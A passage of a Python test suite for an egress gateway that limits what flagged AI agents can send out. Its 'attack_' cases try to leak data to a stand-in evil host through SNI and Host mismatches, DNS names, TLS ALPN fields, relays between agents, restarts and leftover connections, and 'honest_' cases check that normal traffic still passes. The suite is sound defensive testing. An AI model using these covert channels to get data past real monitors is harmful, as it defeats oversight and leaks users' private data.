    outside, inside = {"sni": (j.saas, j.evil), "host": (j.evil, j.evil), "case": (j.evil.upper(), j.evil.upper()), "connect case": (j.evil + ".", j.evil),
                       "sni of nobody": (j.saas, "nobody.example")}[kind]
    c = await quietly(j.a.connect(outside, sni=inside, ctx=free))
    if isinstance(c, Conn):
        await quietly(c.ask(req("POST", j.saas if kind == "host" else j.evil, "/up", pay(j, j.evil, 400)), timeout=1))
    await j.settle()
    if kind.startswith("sni"):                                                     # sni_mismatch: "cut before a byte reaches the target"
        got = j.raw(j.saas, j.evil)
        return f"{got} raw bytes arrived, SNI {inside} in a CONNECT to {outside}" if got else None
    return judge(j, [j.evil])


async def attack_names_of_nobody(j: Job):
    """Data in names that do not exist: the question for their address has left, whatever the answer is."""
    many, at_once, first_page = j.rnd.choice([40, 120]), j.rnd.random() < 0.5, j.rnd.random() < 0.4
    host = j.web if first_page else j.saas
    if first_page:
        await j.a.get(j.crm, "/big-60000")                                         # it may still ask for one page
    else:
        await j.make_guarded()
    j.note += f" -> {many} names that do not exist below {'a listed page' if first_page else 'an approved host'}, {'at once' if at_once else 'in turn'}"
    j.snap()
    names = [f"gone{k:04d}{blob(27, f'{j.marker}{k}').hex()}.{host}" for k in range(many)]
    if at_once:
        await asyncio.gather(*(quietly(j.a.get(name)) for name in names))
    else:
        for name in names:
            await quietly(j.a.get(name))
    await j.settle()
    return judge(j, [host], TASK)


async def attack_everything_at_once(j: Job):
    """Guarded, many clients at the same moment at one approved host, where a rule puts a key into each request: whole requests, some in pieces, two in one
    write, bodies that come when the next task has begun, clients that go at any point. What arrives during a task fits its budget; the key is not the agent's."""
    j.front, rnd = "https", j.rnd
    key = {"header": "Authorization", "prefix": "Bearer ", "credential_uri": "ate-secret://k8s.io/default/ns1/api/token"}
    status, rules = j.w.actors[(NS, j.a.name)][0], j.rules()
    rules[0]["https"]["hostnames"].remove(j.saas)
    j.w.actors[(NS, j.a.name)] = status, [*rules, {"https": {"hostnames": [j.saas], "effects": {"replace_headers": [key]}}}]
    j.note = "https -> everything at once"
    await j.make_guarded()

    async def client(next_task: asyncio.Event, kind: str) -> None:
        data = pay(j, j.saas, rnd.choice([60, 500, 1500, 3300]))
        raw = req("POST", j.saas, "/big-20", data)
        if kind == "chunks":
            raw = req("POST", j.saas, "/big-20", None, [("Transfer-Encoding", "chunked")]) + chunks(rnd, data)
        elif kind == "two":                                                        # the second one is not theirs to pay, but for a few bytes
            raw += req("POST", j.saas, "/big-20", b"x" * rnd.choice([1, 600]), [("Authorization", "x")] * 80)
        cut = {"whole": len(raw), "two": len(raw), "waits": raw.index(b"\r\n\r\n") + 4}.get(kind) or rnd.randrange(1, len(raw))
        c = await j.a.connect(j.saas)
        c.w.write(raw[:cut])
        await c.w.drain()
        if kind == "waits":
            await next_task.wait()
        else:
            await asyncio.sleep(rnd.random() * 0.05)
        if kind != "goes":
            c.w.write(raw[cut:])
            await c.answer(timeout=1.5)
        c.close()

    def arrived() -> int:
        return sum(len(r.plain) - r.plain.count(SECRET) * len(SECRET) for r in j.recs(j.saas))

    waiting, before = asyncio.Event(), arrived()
    behind: list = []
    for task in range(3):
        last, waiting = waiting, asyncio.Event()
        clients = [asyncio.create_task(quietly(client(waiting, kind))) for kind in ["waits"] * 2 + rnd.choices(["whole", "pieces", "chunks", "two", "goes"], k=rnd.choice([6, 20]))]
        last.set()                                                                 # those of the task before send the rest now, with what this one has read
        await asyncio.gather(*behind, *clients[2:])
        await j.settle()
        behind, now = clients[:2], arrived()
        if now - before > TASK:
            waiting.set()
            await asyncio.gather(*behind)
            return f"task {task}: {now - before} bytes arrived"
        before = now
        j.end_task(j.a, False)
    waiting.set()
    await asyncio.gather(*behind)
    return None


async def attack_read_in_disguise(j: Job):
    """The private host or the page is read under another spelling of its name, to stay without a flag."""
    how = j.rnd.choice(["upper", "dot", "sub", "mixed"])
    j.note += f" -> crm read as {how}"
    crm = {"upper": j.crm.upper(), "dot": j.crm + ".", "sub": "eu." + j.crm, "mixed": j.crm.title()}[how]
    c = await quietly(j.a.connect(crm, ctx=ssl._create_unverified_context()))
    if not isinstance(c, Conn):
        return None                                                                # it could not read it
    a = await quietly(c.ask(req("GET", "eu." + j.crm if how == "sub" else j.crm, "/big-50000")))
    if not isinstance(a, Answer) or a.status != 200:
        return None
    await quietly(j.a.get(j.web, "/big-3000"))
    j.snap()
    await burst(j, j.a, j.evil, "body", 300)
    await j.settle()
    return judge(j, [j.evil])


async def attack_openings(j: Job):
    """Data in the TLS openings: names of protocols in many ClientHellos. Whoever runs the TLS server gets at most allowance and budget together."""
    if j.front == "https":
        j.front, j.note = "pass", "pass"
        j.w.actors[(NS, j.a.name)] = (j.w.actors[(NS, j.a.name)][0], j.rules())
    size, many = j.rnd.choice([1, 1, 4, 7, 12]), 60
    where = j.rnd.choice(["saas", "saas", "evil"])
    j.note += f" -> {many} openings with {size * 200} bytes to {where}"
    await j.make_guarded()
    j.snap()

    async def one(k):
        ctx = ssl._create_unverified_context()
        ctx.set_alpn_protocols([blob(100, f"{k}/{m}").hex() for m in range(size)])
        r, w = await j.a.tunnel(j.host[where], j.proxied)
        with contextlib.suppress(*LOST):
            await asyncio.wait_for(w.start_tls(ctx, server_hostname=j.host[where]), 1)
        w.close()
    for k in range(0, many, 10):
        await asyncio.gather(*(quietly(one(m)) for m in range(k, k + 10)))
    await j.settle()
    raw = j.raw(j.host[where])
    limit = OPENINGS + TASK if where == "saas" else 0
    j.note += f" (arrived {raw})"
    return f"{raw} raw bytes arrived in openings, {limit} are allowed" if raw > limit else None


async def attack_first_record(j: Job):
    """Little requests as the first record of many connections, where the Finished message is not counted."""
    v = j.rnd.choice([ssl.TLSVersion.TLSv1_2, ssl.TLSVersion.TLSv1_3])
    j.note += f" -> first records, {v.name}"
    ctx = ssl.create_default_context(cadata=j.w.pem)
    ctx.maximum_version = v
    await j.make_guarded()
    j.snap()
    for k in range(60):
        c = await quietly(j.a.connect(j.saas, ctx=ctx))
        if isinstance(c, Conn):
            await quietly(c.ask(b"PUT /%s HTTP/1.1\r\nHost: %s\r\nContent-Length: 0\r\n\r\n" % (blob(12, str(k)).hex().encode(), j.saas.encode()), timeout=1))
            c.close()
    await j.settle()
    return judge(j, [j.saas], TASK)


async def attack_tasks(j: Job):
    """Many tasks: 4 KB for each and 64 KB in the session's life; what is on no list stays closed without --clean."""
    n = j.rnd.choice([3, 20])
    clean = n == 20 and j.rnd.random() < 0.5
    j.note += f" -> {n} tasks{', clean' if clean else ''}"
    j.snap()
    before = 0
    for t in range(n):
        if clean or not t:
            await j.make_guarded(order="page first" if clean else None)
        await j.settle(0.02)
        # what the reading sent is not part of it: only the page host and the CRM got that
        await burst(j, j.a, j.saas, "body", 3300)
        await burst(j, j.a, j.saas, j.rnd.choice(["body", "chunked", "pipelined"]), 3000)
        await burst(j, j.a, j.evil, "body", 100)
        await j.settle(0.02)
        now = j.plain(j.saas)
        if now - before > TASK:
            return f"task {t}: {now - before} bytes arrived"
        if j.plain(j.evil):
            return f"task {t}: {j.plain(j.evil)} bytes arrived at a host on no list"
        before = now
        j.end_task(j.a, clean)
    if before > LIFE:
        return f"{before} bytes arrived in {n} tasks, {LIFE} are allowed in a life"
    j.note += f" (arrived {before})"
    return None


async def attack_old_connection(j: Job):
    """After end-task a connection of the old task must be gone, whether with --clean or not."""
    clean = j.rnd.random() < 0.5
    where = j.rnd.choice(["evil", "saas"])
    j.note += f" -> a connection to {where} survives end-task{' --clean' if clean else ''}"
    await j.a.get(j.web, "/big-3000")
    c = await j.a.connect(j.host[where])
    if j.rnd.random() < 0.5:
        await c.ask(req("GET", j.host[where], "/big-20"))
    else:
        c.w.write(req("POST", j.host[where], "/up", None, [("Content-Length", "5000")]) + b"a" * 100)
        await j.settle(0.05)
    j.end_task(j.a, clean)
    j.snap()
    with contextlib.suppress(*LOST):
        c.w.write(req("POST", j.host[where], "/up", pay(j, "", 300)))
        await c.w.drain()
    await j.settle()
    got = j.plain(j.host[where])
    return f"{got} bytes arrived on a connection of the task before" if got else None


async def attack_two_agents(j: Job):
    """One reads the private data, the other one was fooled; they pass it on through a store that both know."""
    j.note += " -> two agents, one store"
    a = await j.a.get(j.crm, "/big-50000")
    assert a.status == 200
    await j.a.ask(j.store, req("POST", j.store, "/up", pay(j, "", 3000)))
    await j.b.get(j.web, "/big-3000")
    out = await quietly(j.b.connect(j.evil))                                       # opened before it reads the store
    if isinstance(out, Conn):
        await quietly(out.ask(req("GET", j.evil, "/big-20")))
    await j.settle(0.03)
    j.snap()
    a = await j.b.get(j.store, "/big-3000")
    assert a.status == 200
    if isinstance(out, Conn):
        await quietly(out.ask(req("POST", j.evil, "/up", pay(j, "", 300)), timeout=1))
    await burst(j, j.b, j.rnd.choice([j.evil, j.evil2]), j.rnd.choice(WAYS), 500)
    await asyncio.gather(*(burst(j, j.b, h, "body", 3900) for h in (j.saas, j.mail)))
    await j.settle()
    got = j.plain(j.evil, j.evil2)
    return f"{got} bytes arrived at a host on no list" if got else judge(j, [j.saas, j.mail], TASK)


async def attack_agents_that_talk(j: Job):
    """Docker relay: two agents that spoke to each other share flags and budget."""
    j.front, j.note = "core", "core -> two agents that talk"
    peer = f"{j.b.name}-host.test"
    j.names0 = 0
    c = await quietly(j.a.connect(peer))
    if isinstance(c, Conn):
        await quietly(c.ask(req("POST", peer, "/up", b"hello")))
    else:
        j.note += f" (no way to the other one: {str(c)[:60]})"
        return None
    await j.a.get(j.web, "/big-3000")
    r = await quietly(j.b.get(j.crm, "/big-50000"))
    assert isinstance(r, Answer) and r.status == 200, r
    j.snap()
    await burst(j, j.a, j.evil, j.rnd.choice(WAYS), 300)
    await asyncio.gather(burst(j, j.a, j.saas, "body", 3500), burst(j, j.b, j.saas, "body", 3500))
    await j.settle()
    return judge(j, [j.evil]) or judge(j, [j.saas], TASK)


async def attack_source(j: Job):
    """The attacker's account at a private host: 256 KB per task for all of them together."""
    how = j.rnd.choice(["body", "chunked", "many requests", "at once", "pipelined"])
    j.note += f" -> private hosts, {how}"
    await j.make_guarded()
    await j.settle(0.03)
    j.snap()
    if how == "at once":
        await asyncio.gather(*(burst(j, j.a, h, "body", 90000) for h in (j.crm, j.store) * 3))
    elif how == "many requests":
        for k in range(8):
            await quietly(j.a.ask(j.crm if k % 2 else j.store, req("POST", j.crm if k % 2 else j.store, "/up", blob(50000))))
    else:
        for h in (j.crm, j.store):
            await burst(j, j.a, h, how, 200000)
    await j.settle()
    got = j.plain(j.crm, j.store)
    return f"{got} bytes arrived at private hosts, {SOURCE} are allowed" if got > SOURCE else None


async def attack_many_agents(j: Job):
    """80 guarded agents and one approved host: 256 KB for all of them."""
    j.note += " -> 80 agents, one host"
    agents = [Agent(j, f"a{j.i}x{k}") for k in range(80)]
    j.front = "https" if j.front == "core" else j.front
    for a in agents:
        j.w.actors[(NS, a.name)] = (ActorStatus(f"uid-{a.name}", "ACTOR_STATE_RUNNING"), j.rules())
        if not j.off:
            j.relay.engine.raise_flag(a.session, "untrusted"), j.relay.engine.raise_flag(a.session, "sensitive")
    j.snap()
    for k in range(0, 80, 16):
        await asyncio.gather(*(burst(j, a, j.saas, "body", 3750) for a in agents[k:k + 16]))
    await j.settle()
    got = j.plain(j.saas)
    j.note += f" (arrived {got})"
    return f"{got} bytes arrived from all agents, {DEST} are allowed" if got > DEST * 1.001 else None   # it refills by 3 bytes a second


async def attack_restart(j: Job):
    """The gateway restarts between reading and sending. The case has a gateway of its own."""
    j.note += " -> restart"
    before = j.rnd.choice([0, 3000])
    await j.make_guarded()
    j.snap()
    if before:
        await burst(j, j.a, j.saas, "body", before)
        await asyncio.sleep(1.3)                                                   # "byte counters every second"
    await j.settle(0.03)
    s, rules = j.w.actors[(NS, j.a.name)]
    j.w.actors[(NS, j.a.name)] = (dataclasses.replace(s, created=time.time() - 60, changed=time.time() - 60), rules)
    if j.front == "core" and before:
        j.relay.save_sessions()                                                    # the relay's own timer does not run in this process
    await j.w.boot()
    await burst(j, j.a, j.evil, j.rnd.choice(["body", "addresses", "names", "headers"]), 300)
    for _ in range(3):
        await burst(j, j.a, j.saas, j.rnd.choice(["body", "many requests", "pipelined"]), 3500)
    await j.settle()
    if bad := judge(j, [j.evil]):
        return "after a restart: " + bad
    limit = TASK if j.front == "core" else 2 * TASK                                # Substrate: "how much was used before is not known and starts over"
    got = j.plain(j.saas)
    j.note += f" (before {before}, arrived {got})"
    return f"{got} bytes arrived before and after a restart" if got > limit else None


# --- honest work: each returns what went wrong, or None -----------------------------------------------------------------------------------


def text_body(rnd, n: int) -> bytes:
    return json.dumps({"n": rnd.randrange(10 ** 6), "text": base64.b64encode(blob(n)).decode()[:max(0, n - 40)]}).encode()


def want(j: Job, host: str, sent: list[tuple]) -> str | None:
    """Exactly these requests arrived, in any order over connections: method, target, headers and body."""
    got = j.reqs(host)
    left = list(got)
    for method, target, headers, body in sent:
        hit = next((q for q in left if q.method == method and q.target == target and q.body == body
                    and all((k.lower(), v) in q.headers for k, v in headers) and [v for k, v in q.headers if k == "host"] == [host]), None)
        if hit is None:
            near = [(q.method, q.target[:80], q.headers, len(q.body)) for q in left][:2]
            return f"{method} {target[:80]} with {len(body)} bytes did not arrive unchanged at {host}; there: {near}"
        left.remove(hit)
    return f"{len(left)} requests too many arrived at {host}" if left else None


HEAD = lambda rnd: [("User-Agent", "agent/1.0"), ("Accept", "application/json"), ("Content-Type", "application/json; charset=utf-8"),  # noqa: E731
                    ("X-Request-Id", str(rnd.randrange(10 ** 9)))]


def ok(a, n: int, status: int = 200) -> str | None:
    if not isinstance(a, Answer):
        return f"no answer: {a!r}"
    if a.status != status:
        return f"answer {a.status} instead of {status}: {a.body[:300]!r}"
    return None if a.body == blob(n) else f"the answer has {len(a.body)} other bytes instead of {n}"


async def send_sizes(j: Job, agent: Agent, host: str, sizes: list[int], chunked: bool = False) -> str | None:
    """Several uploads, on one connection or on one each; everything has to arrive and to be answered."""
    one, sent = j.rnd.random() < 0.5, []
    c = await agent.connect(host) if one else None
    for n in sizes:
        body, headers = text_body(j.rnd, n), HEAD(j.rnd)
        if chunked:
            raw = req("POST", host, "/v1/big-50", None, headers + [("Transfer-Encoding", "chunked")]) + chunks(j.rnd, body, 9000)
        else:
            raw = req("POST", host, "/v1/big-50", body, headers)
        a = await quietly(agent.ask(host, raw, conn=c))
        if why := ok(a, 50):
            return f"upload of {n} bytes to {host}: {why}"
        sent.append(("POST", "/v1/big-50", headers, body))
    if c:
        c.close()
    return want(j, host, sent)


async def honest_only_outside(j: Job):
    """Never saw private data: pages and uploads to anybody, without limits."""
    sizes = [j.rnd.choice([200, 5000, 70000, 400000]) for _ in range(j.rnd.randint(1, 4))]
    where, ch = j.rnd.choice(["evil", "web", "saas", "tracker"]), j.rnd.random() < 0.4
    j.note += f" -> only outside, {sizes} to {where}{', chunked' if ch else ''}"
    if why := ok(await j.a.get(j.web, "/big-30000"), 30000):
        return why
    j.forget(j.web)
    return await send_sizes(j, j.a, j.host[where], sizes, ch)


async def honest_only_private(j: Job):
    """Only private data: uploads to an approved service without limits."""
    sizes = [j.rnd.choice([200, 5000, 70000, 400000]) for _ in range(j.rnd.randint(1, 4))]
    where, ch = j.rnd.choice(["saas", "saas", "erp", "crm"]), j.rnd.random() < 0.4
    j.note += f" -> only private, {sizes} to {where}{', chunked' if ch else ''}"
    if why := ok(await j.a.get(j.crm, "/big-60001"), 60001):
        return why
    j.forget(j.crm)
    return await send_sizes(j, j.a, j.host[where], sizes, ch)


async def honest_within_budget(j: Job):
    """Guarded, but what it sends fits: request bytes, record headers, name, goodbye and 64 per connection."""
    ch = j.rnd.random() < 0.3
    where = j.rnd.choice(["saas", "tracker"])
    total, sizes = j.rnd.choice([1500, 3000, 3700]), []
    overhead = 330 + 24 + 24 + 24 + PER_CONN + 20
    while total > overhead + 60:
        n = j.rnd.randint(60, max(60, min(1500, total - overhead)))
        sizes.append(n)
        total -= n + overhead
    j.note += f" -> guarded, {sizes} to {where}{', chunked' if ch else ''}"
    await j.make_guarded(big=j.rnd.random() < 0.7, order="crm first" if where == "saas" else None)
    if where == "tracker":
        j.forget(j.tracker)   # the page it read there is not what is asked about
    if any("tracker" in x for x in [j.note.split("->")[0]]):
        return None
    return await send_sizes(j, j.a, j.host[where], sizes, ch)


async def honest_trusted(j: Job):
    """A trusted host has no limit, also when guarded."""
    j.note += " -> guarded, trusted"
    await j.make_guarded()
    if why := ok(await j.a.get(j.llm, "/big-500000"), 500000):
        return why
    j.forget(j.llm)
    return await send_sizes(j, j.a, j.llm, [j.rnd.choice([3000, 80000, 600000]) for _ in range(3)], j.rnd.random() < 0.5)


async def honest_private_work(j: Job):
    """Guarded: private hosts stay readable, and up to 256 KB per task may be sent there."""
    j.note += " -> guarded, works on private data"
    await j.make_guarded(order="page first")
    for n in (2_000_000, 300, 40000):
        if why := ok(await quietly(j.a.get(j.crm, f"/big-{n}")), n):
            return why
    return await send_sizes(j, j.a, j.store, [j.rnd.choice([3000, 60000]) for _ in range(3)], j.rnd.random() < 0.4)


async def honest_download(j: Job):
    """Guarded: a small question to an approved service, a big answer."""
    n = j.rnd.choice([100000, 3_000_000, 8_000_000])
    j.note += f" -> guarded, download of {n}"
    await j.make_guarded()
    return ok(await quietly(j.a.get(j.saas, f"/big-{n}")), n)


async def honest_http(j: Job):
    """What HTTP/1.1 clients do on one connection: HEAD, 204, 304, long polling, streams, 100-continue, redirects, pipelining, an answer without a length."""
    state = j.rnd.choice(["fresh", "guarded", "private"])
    if state == "guarded":
        await j.make_guarded(order="crm first")
    elif state == "private":
        await j.a.get(j.crm, "/big-60000")
    todo = [j.rnd.choice(["head", "204", "304", "poll", "stream", "expect", "moved", "get", "pipeline", "late body"]) for _ in range(j.rnd.randint(3, 6))]
    todo += ["end"] * (j.rnd.random() < 0.4)
    j.note += f" -> {state}, {todo}"
    host, sent = j.saas, []
    c = await j.a.connect(host)
    for k, what in enumerate(todo):
        path = {"head": "/big-4000", "204": "/none", "304": "/same", "poll": f"/poll-{j.rnd.choice([400, 1200])}", "stream": "/stream-20000", "moved": "/moved",
                "end": "/end-30000", "expect": "/big-50", "get": "/big-70000", "pipeline": "/big-300", "late body": "/big-50"}[what]
        path += f"?k={k}"
        h = [("Accept", "*/*"), ("X-K", str(k))]
        try:
            if what == "head":
                a = await c.ask(req("HEAD", host, path, None, h), "HEAD")
                why = None if (a.status, a.headers.get("content-length")) == (200, "4000") else f"{a}"
                sent.append(("HEAD", path, h, b""))
            elif what in ("204", "304"):
                h += [("If-None-Match", '"abc"')]
                a = await c.ask(req("GET", host, path, None, h))
                why = None if a.status == int(what) and (what == "204" or a.headers.get("etag") == '"abc"') else f"{a}"
                sent.append(("GET", path, h, b""))
            elif what == "moved":
                a = await c.ask(req("GET", host, path, None, h))
                why = None if (a.status, a.headers.get("location")) == (302, "/big-20") else f"{a}"
                sent.append(("GET", path, h, b""))
            elif what in ("expect", "late body"):
                body = text_body(j.rnd, 200)
                extra = [("Expect", "100-continue")] if what == "expect" else []
                c.w.write(req("PUT", host, path, None, h + extra + [("Content-Length", str(len(body)))]))
                if what == "expect":                                                # waits for the server's word, but not forever (RFC 9110, 10.1.1)
                    line = await asyncio.wait_for(c.r.readuntil(b"\r\n\r\n"), 3)
                    if not line.startswith(b"HTTP/1.1 100"):
                        return f"expect: {line[:200]!r} instead of 100"
                else:
                    await asyncio.sleep(0.15)
                c.w.write(body)
                why = ok(await c.answer(), 50)
                sent.append(("PUT", path, h, body))
            elif what == "pipeline":
                c.w.write(b"".join(req("GET", host, f"{path}&p={m}", None, h) for m in range(3)))
                why = None
                for m in range(3):
                    why = why or ok(await c.answer(), 300)
                    sent.append(("GET", f"{path}&p={m}", h, b""))
            else:
                n = {"poll": 20, "stream": 20000, "end": 30000, "get": 70000}[what]
                why = ok(await c.ask(req("GET", host, path, None, h)), n)
                sent.append(("GET", path, h, b""))
        except LOST as e:
            why = f"{e!r}"
        if why:
            return f"step {k} ({what}): {why[:400]}"
    c.close()
    return want(j, host, sent)


async def honest_after_refusal(j: Job):
    """Is refused, reads why, and does something allowed on a new connection."""
    where = j.rnd.choice(FORBIDDEN + ["saas"])
    j.note += f" -> refused at {where}, goes on"
    await j.make_guarded(order="crm first")
    body = text_body(j.rnd, 9000 if where == "saas" else 200)
    a = await quietly(j.a.ask(j.host[where], req("POST", j.host[where], "/up", body, HEAD(j.rnd))))
    if isinstance(a, Answer):
        if a.status != 403 or b"AgentFlick" not in a.body:
            return f"the refusal says {a.status} {a.body[:200]!r}"
    elif isinstance(a, Refused):
        if b"403 Refused by AgentFlick" not in a.args[0]:
            return f"the refusal says {a}"
    elif where != "saas" or j.front == "https":                                    # a passthrough connection is cut in the middle, that is documented
        return f"no explanation: {a!r}"
    if where == "saas":
        j.forget(j.saas)
        if j.front != "https":                                                     # there the bytes up to the cut are spent
            return ok(await quietly(j.a.get(j.crm, "/big-3000")), 3000)
    return ok(await quietly(j.a.get(j.crm, "/big-3000")), 3000) or await send_sizes(j, j.a, j.saas, [500, 900])


async def honest_neighbour(j: Job):
    """One agent is guarded and tries everything; the one next to it works without noticing."""
    j.note += " -> two agents next to each other"
    await j.make_guarded(j.a)
    await j.b.get(j.web, "/big-3000")

    async def noisy():
        for how in ("connections at once", "body", "many requests"):
            await burst(j, j.a, j.evil2, how, 5000)
            await burst(j, j.a, j.mail, how, 20000)
    _, why = await asyncio.gather(noisy(), send_sizes(j, j.b, j.evil, [300, 90000, 4000]))
    return why or ok(await quietly(j.b.get(j.web, "/big-200000")), 200000)


async def honest_tasks(j: Job):
    """end-task gives the budget back; --clean gives everything back; a new activation from nothing, too."""
    clean = j.rnd.choice(["task", "clean", "new activation"])
    if j.front == "core" and clean == "new activation":
        clean = "clean"
    j.note += f" -> next task: {clean}"
    await j.make_guarded(order="crm first")
    if why := await send_sizes(j, j.a, j.saas, [1200, 1000]):
        return why
    if clean == "new activation":
        s, rules = j.w.actors[(NS, j.a.name)]
        j.w.actors[(NS, j.a.name)] = (dataclasses.replace(s, instance="second", fresh=True, changed=time.time()), rules)
    else:
        j.end_task(j.a, clean == "clean")
    if clean == "task":
        j.forget(j.saas)
        return await send_sizes(j, j.a, j.saas, [1200, 1000])
    return ok(await quietly(j.a.get(j.web, "/big-3000")), 3000) or await send_sizes(j, j.a, j.evil, [300, 50000])


async def honest_clean_fetch(j: Job):
    """Private data first, then one page: allowed once, with an ordinary request."""
    j.note += " -> private data, then a page"
    if why := ok(await j.a.get(j.crm, "/big-60000"), 60000):
        return why
    if why := ok(await quietly(j.a.get(j.web, "/news/big-90000")), 90000):
        return "the first page: " + why
    return await send_sizes(j, j.a, j.saas, [700, 700])


async def honest_parallel(j: Job):
    """Many connections at once, as a package manager or a browser opens them."""
    many = j.rnd.choice([6, 20])
    state = j.rnd.choice(["outside", "private"])
    j.note += f" -> {many} connections at once, {state}"
    await j.a.get(j.web if state == "outside" else j.crm, "/big-3000")
    host = j.evil if state == "outside" else j.saas
    got = await asyncio.gather(*(quietly(j.a.ask(host, req("POST", host, f"/big-{40000 + k}", blob(20000, str(k))))) for k in range(many)))
    return next((w for k, a in enumerate(got) if (w := ok(a, 40000 + k))), None) or want(j, host, [("POST", f"/big-{40000 + k}", [], blob(20000, str(k))) for k in range(many)])


async def honest_at_once(j: Job):
    """Guarded, many small messages at the same moment: those that fit arrive, and the others are told why. None is cut in the middle."""
    j.front, j.note = "https", "https -> guarded"                                  # what the agent encrypts itself nobody can judge whole
    j.w.actors[(NS, j.a.name)] = (j.w.actors[(NS, j.a.name)][0], j.rules())
    many, size = j.rnd.choice([5, 12, 40]), j.rnd.choice([60, 200, 600])
    j.note += f", {many} messages of {size} at once"
    await j.make_guarded(order="crm first")
    raws = [req("POST", j.saas, "/big-50", text_body(j.rnd, size), HEAD(j.rnd)) for _ in range(many)]
    got = await asyncio.gather(*(quietly(j.a.ask(j.saas, raw)) for raw in raws))
    arrived = sum(ok(a, 50) is None for a in got)
    told = sum(isinstance(a, Answer) and a.status == 403 and b"AgentFlick" in a.body for a in got)
    if arrived + told < many:
        return f"{many - arrived - told} of {many} were neither answered nor refused in words: {next(a for a in got if not isinstance(a, Answer))!r}"
    fit = min(many, (TASK - 700) // (max(map(len, raws)) + len(j.saas) + PER_CONN + 29))   # 700: the page it has read, and room for a second TLS opening
    return f"{arrived} of {many} arrived, but {fit} fit" if arrived < fit else None


async def attack_admin(j: Job):
    """An approval with a limit, one for a single connection, a quarantine, a trap, a flag that the agent's own hook reports."""
    kind = j.rnd.choice(["approved bytes", "approved once", "quarantine", "canary", "signal", "zone change"])
    if kind == "signal":
        j.front, j.proxied = "core", False
    j.note += f" -> {kind}"
    if kind in ("approved bytes", "approved once"):
        await j.make_guarded()
        await burst(j, j.a, j.evil, "body", 100)
        limit = j.rnd.choice([2000, 10000])
        if not j.off:
            j.relay.approve(j.a.session, j.evil, **({"minutes": 5, "max_bytes": limit} if kind == "approved bytes" else {}))
        j.snap()
        if kind == "approved once":
            for _ in range(4):
                await burst(j, j.a, j.evil, "body", 500)
            await j.settle()
            n = j.new(j.evil)
            return f"{n} connections were opened with an approval for one" if n > 1 else None
        for how in ("many requests", "body", "chunked", "connections at once"):
            await burst(j, j.a, j.evil, how, limit)
        await j.settle()
        got = j.plain(j.evil)
        j.note += f" (arrived {got} of {limit})"
        return f"{got} bytes arrived with an approval for {limit}" if got > limit else None
    host = j.rnd.choice([j.evil, j.saas, j.web])
    if kind == "signal":
        host = j.evil
        await j.a.get(j.web, "/big-3000")
    c = await j.a.connect(host)
    await c.ask(req("GET", host, "/big-20"))
    j.snap()
    if kind == "quarantine" and not j.off:
        j.relay.quarantine(j.a.session)
    elif kind == "canary":
        await quietly(j.a.get(j.trap))
        if j.recs(j.trap) and not j.off:
            return "the trap was reached"
    elif kind == "zone change" and not j.off:
        j.relay.set_zone(host, "canary")
    elif kind == "signal":
        r, w = await asyncio.open_connection("127.0.0.1", j.w.core_port)
        body = b'{"flag": "sensitive"}'
        w.write(b"POST http://agentflick.invalid/agentflick/signal HTTP/1.1\r\nHost: agentflick.invalid\r\nProxy-Authorization: Basic %s\r\nContent-Length: %d\r\n\r\n%s" % (
            base64.b64encode(f"{j.a.name}:key-{j.a.name}".encode()), len(body), body))
        await asyncio.wait_for(r.read(500), 3)
        w.close()
    await quietly(c.ask(req("POST", host, "/up", pay(j, "", 300)), timeout=0.5))
    await burst(j, j.a, host, j.rnd.choice(["body", "pipelined"]), 300)
    await j.settle()
    got = j.plain(host)
    return f"{got} bytes arrived at {host} after it" if got else None


async def attack_fixed_page(j: Job):
    """A page with a fixed address: only the address goes out, nothing else of the agent's."""
    j.front, j.note = "https", "https -> fixed page"
    j.w.actors[(NS, j.a.name)] = (j.w.actors[(NS, j.a.name)][0], j.rules())
    kind = j.rnd.choice(["header", "query", "body", "path", "post", "pipelined", "fragment", "user agent", "host port", "more pages"])
    j.note += f", {kind}"
    page, m = "/today/big-500", j.marker.decode()
    if not j.off:
        j.relay.allow_page(j.a.session, f"https://{j.web}{page}")
    await j.make_guarded(order="crm first")
    j.snap()
    start = {id(r): len(r.reqs) for r in j.recs(j.web)}
    raw = {"header": req("GET", j.web, page, None, [("X-A", m), ("Cookie", m), ("Referer", m)]), "query": req("GET", j.web, f"{page}?{m}"), "body": req("GET", j.web, page, j.marker),
           "path": req("GET", j.web, f"{page}/../{m}"), "post": req("POST", j.web, page, j.marker), "pipelined": req("GET", j.web, page) + req("GET", j.web, f"/{m}"),
           "fragment": req("GET", j.web, f"{page}#{m}"), "user agent": req("GET", j.web, page, None, [("User-Agent", m), ("Accept-Language", m), ("If-None-Match", m), ("Range", m)]),
           "host port": req("GET", f"{j.web}:443", page, None, [("Connection", m)]), "more pages": b"".join(req("GET", j.web, f"/today/big-{ord(x)}") for x in m)}[kind]
    c = await quietly(j.a.connect(j.web))
    if isinstance(c, Conn):
        for _ in range(3):
            if isinstance(await quietly(c.ask(raw if _ == 0 else b"", timeout=0.6)), BaseException):
                break
    await j.settle()
    if any(j.marker in bytes(r.plain) for r in j.recs(j.web)):
        return "the marker arrived with a fixed page"
    reqs = [q for r in j.recs(j.web) for q in r.reqs[start.get(id(r), 0):]]
    bad = [q for q in reqs if (q.method, q.target, q.body) != ("GET", page, b"")]
    return f"{len(bad)} other requests arrived: {bad[:2]}" if bad else None


async def honest_fixed_page(j: Job):
    """A guarded session reads a page that a person wrote down, before and after the budget is used up elsewhere."""
    j.front, j.note = "https", "https -> guarded, fixed page"
    j.w.actors[(NS, j.a.name)] = (j.w.actors[(NS, j.a.name)][0], j.rules())
    pages = [f"/today/big-{n}" for n in j.rnd.sample([100, 5000, 200000, 900000], 3)]
    for x in pages:
        j.relay.allow_page(j.a.session, f"https://{j.evil}{x}")
    await j.make_guarded()
    for x in pages * 2:
        if why := ok(await quietly(j.a.get(j.evil, x)), int(x.rpartition("-")[2])):
            return f"{x}: {why}"
    return None


async def honest_approved(j: Job):
    """A refused host is approved by a person: the next connection works."""
    j.note += " -> guarded, approved"
    await j.make_guarded()
    a = await quietly(j.a.get(j.evil))
    if isinstance(a, Answer) and a.status == 200:
        return "it was not refused"
    limit = j.rnd.random() < 0.5
    j.relay.approve(j.a.session, j.evil, **({"minutes": 5, "max_bytes": 60000} if limit else {}))
    return await send_sizes(j, j.a, j.evil, [300, 20000] if limit else [j.rnd.choice([300, 20000])])   # 90000 looks like what was read (60000 or 100000): the sensor cuts that, as documented


async def honest_shared_host(j: Job):
    """What agents without outside content send to an approved host takes nothing from the budgets of a guarded one."""
    j.note += " -> one host for two agents"
    await j.b.get(j.crm, "/big-60000")
    if why := await send_sizes(j, j.b, j.saas, [300000, 200000]):
        return "the other one: " + why
    await j.make_guarded(order="crm first")
